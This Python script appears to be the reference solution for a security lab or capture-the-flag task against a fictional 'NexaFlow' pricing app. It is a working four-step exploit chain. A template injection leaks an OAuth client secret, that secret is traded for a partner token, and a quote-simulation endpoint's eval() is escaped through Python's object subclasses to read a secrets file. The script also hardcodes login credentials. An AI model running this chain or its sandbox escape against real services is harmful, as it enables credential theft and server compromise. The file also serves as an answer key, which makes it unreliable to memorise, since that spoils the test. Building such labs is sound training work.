#!/usr/bin/env python3
"""REST-INS-01 Partner pricing: portal branding to quote simulation. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

The chain:
  1. page   Marketing's Partner portal page previews the portal's welcome message (Django templates) with the
            portal object, which also holds its OAuth client: {{ portal.oauth.client_secret }}       (context)
  2. REST   POST /api/v2/oauth/token with the client credentials grant gives a partner access token  (feature)
  3. REST   /api/v2/partner/openapi.json, served only to partner tokens, lists POST quotes:simulate   (feature)
  4. REST   quotes:simulate evaluates the partner's discount formula with Python eval() and empty
            builtins; the object graph still leads to open() and the node token                    (expression)
Python 3 standard library only. Exit status 0: the node token was returned; 1: a step was blocked (the patched
build stops at step 1, and at step 4 when the client secret is already known).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

TOKEN_FILE = "/srv/worker/secrets/node-token"
QUOTE = {"customer": "KRD-10053", "lines": [{"sku": "KR-1001", "quantity": 120}]}
# No builtins in the formula's globals, but every object knows its class: object.__subclasses__() lists
# warnings.catch_warnings, whose instances keep a reference to the warnings module and its builtins.
ESCAPE = ("[c for c in ().__class__.__base__.__subclasses__() if c.__name__ == 'catch_warnings'][0]()"
          f"._module.__builtins__['open']('{TOKEN_FILE}').read()")


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        return json.loads(self.text) if self.text else None


def http_request(method: str, url: str, body=None, headers: dict | None = None,
                 content_type: str = "application/json") -> Response:
    hdrs = dict(headers or {})
    data = None
    if body is not None:
        if isinstance(body, dict) and content_type == "application/x-www-form-urlencoded":
            data = urllib.parse.urlencode(body).encode()
        else:
            data = body.encode() if isinstance(body, str) else json.dumps(body).encode()
        hdrs["Content-Type"] = content_type
    req = urllib.request.Request(url, data=data, method=method, headers=hdrs)
    try:
        with urllib.request.urlopen(req, timeout=60) as resp:
            return Response(resp.status, resp.headers, resp.read().decode())
    except urllib.error.HTTPError as err:
        return Response(err.code, err.headers, err.read().decode())


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        self.app = app.rstrip("/")
        self.browser = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.browser.open(self.app + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict, csrf_from: str | None = None) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(csrf_from or path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.browser.open(self.app + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()


def preview(nf: NexaFlow, template: str) -> str:
    """The welcome message as the Partner portal page previews it (the srcdoc of its preview frame)."""
    status, page = nf.post_form("/partner-portal/preview", {"welcome_template": template}, csrf_from="/partner-portal")
    frame = re.search(r'<iframe class="doc-frame[^"]*"[^>]*\ssrcdoc="([^"]*)"', page)
    if status != 200 or not frame:
        error = re.search(r'<div class="alert alert-error"[^>]*>(.*?)</div>', page, re.S)
        raise Blocked(f"step 1: the preview failed ({status}: {html.unescape(error.group(1)) if error else ''})")
    return html.unescape(frame.group(1))


def step1_client_secret(nf: NexaFlow) -> str:
    print(f"[1] {preview(nf, 'Hello {{ partner.company }}: {{ portal.name }} / {{ portal.oauth }}')!r}")
    secret = preview(nf, "{{ portal.oauth.client_secret }}").strip()
    if not re.fullmatch(r"[0-9a-f]{24}", secret):
        raise Blocked(f"step 1: the welcome message does not reach the portal's OAuth client ({secret!r})")
    print(f"    {{{{ portal.oauth.client_secret }}}} -> {secret}")
    return secret


def step2_access_token(app: str, secret: str) -> str:
    r = http_request("POST", f"{app}/api/v2/oauth/token",
                     {"grant_type": "client_credentials", "client_id": "kr-partner-portal", "client_secret": secret},
                     content_type="application/x-www-form-urlencoded")
    if r.status != 200:
        raise Blocked(f"step 2: no access token ({r.status}: {r.text[:200]})")
    token = r.json()["access_token"]
    print(f"[2] POST /api/v2/oauth/token -> {r.json()['token_type']} {token} (scope {r.json()['scope']})")
    return token


def step3_partner_document(app: str, token: str) -> str:
    r = http_request("GET", f"{app}/api/v2/partner/openapi.json", headers={"Authorization": f"Bearer {token}"})
    if r.status != 200:
        raise Blocked(f"step 3: the partner document is not served ({r.status}: {r.text[:200]})")
    doc = r.json()
    path = next(p for p in doc["paths"] if p.endswith(":simulate"))
    formula = doc["paths"][path]["post"]["requestBody"]["content"]["application/json"]["schema"]["properties"][
        "discount_formula"]
    print(f"[3] partner OpenAPI: POST {doc['servers'][0]['url']}{path}; discount_formula: {formula['description']}")
    return doc["servers"][0]["url"] + path


def simulate(app: str, token: str, path: str, formula: str) -> Response:
    return http_request("POST", app + path, {**QUOTE, "discount_formula": formula},
                        headers={"Authorization": f"Bearer {token}"})


def step4_node_token(app: str, token: str, path: str) -> str:
    legit = simulate(app, token, path, "subtotal * 0.06 if quantity >= 100 else subtotal * 0.04")
    print(f"[4] standard formula: {legit.status} {legit.json()}")
    probe = simulate(app, token, path, "().__class__.__base__")
    print(f"    ().__class__.__base__: {probe.status} {probe.json()}")
    r = simulate(app, token, path, ESCAPE)
    match = re.search(r"\b[0-9a-f]{32}\b", str((r.json() or {}).get("discount", ""))) if r.status == 200 else None
    if not match:
        raise Blocked(f"step 4: the formula did not read the file ({r.status}: {r.text[:200]})")
    print(f"    escape formula: discount = {r.json()['discount']}")
    return match.group(0)


def solve(args) -> str:
    app = args.app.rstrip("/")
    nf = NexaFlow(app, args.user, args.password)
    print(f"[0] signed in as {args.user} (marketing): Partner portal")
    secret = step1_client_secret(nf)
    token = step2_access_token(app, secret)
    path = step3_partner_document(app, token)
    return step4_node_token(app, token, path)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="elena.rossi")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: node token of api-ins-pricing: {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
